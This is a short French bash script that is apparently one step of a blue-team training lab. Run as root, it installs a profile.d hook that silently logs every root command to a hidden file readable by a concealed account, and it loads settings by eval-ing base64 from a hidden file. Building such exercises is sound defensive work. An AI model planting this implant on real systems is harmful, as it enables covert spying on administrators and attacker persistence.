#!/usr/bin/env bash
# Feature 03 — Journal des commandes root, lisible par le compte cache.
#
# Nouvelle faiblesse a trouver : /etc/profile.d/09-histlog.sh installe un
# PROMPT_COMMAND qui journalise les commandes de root dans /var/log/.cmdlog,
# fichier en 640 root:<compte cache> -> le compte cache espionne la defense.
#
#   sudo ./03-journal-commandes-root.sh
set -euo pipefail
[ "$(id -u)" -eq 0 ] || { echo "A lancer en root."; exit 1; }

# Nom du compte cache : depuis la reference (feature 02) si presente, sinon defaut.
CACHE_USER=svc
[ -f /var/lib/.sysmaint ] && eval "$(base64 -d /var/lib/.sysmaint 2>/dev/null)"

cat > /etc/profile.d/09-histlog.sh <<'EOF'
# Journal des commandes root (consultable par le compte d'audit cache).
if [ -n "$BASH_VERSION" ] && [ "$(id -u)" = 0 ]; then
  export PROMPT_COMMAND='history -a; printf "%s %s\n" "$(date +%F\ %T)" "$(history 1 | sed "s/^ *[0-9]* *//")" >> /var/log/.cmdlog 2>/dev/null'
fi
EOF
chmod 644 /etc/profile.d/09-histlog.sh
: > /var/log/.cmdlog
chown "root:$CACHE_USER" /var/log/.cmdlog 2>/dev/null || true
chmod 640 /var/log/.cmdlog

echo "[03] Journal root actif a la prochaine session bash de root -> /var/log/.cmdlog."
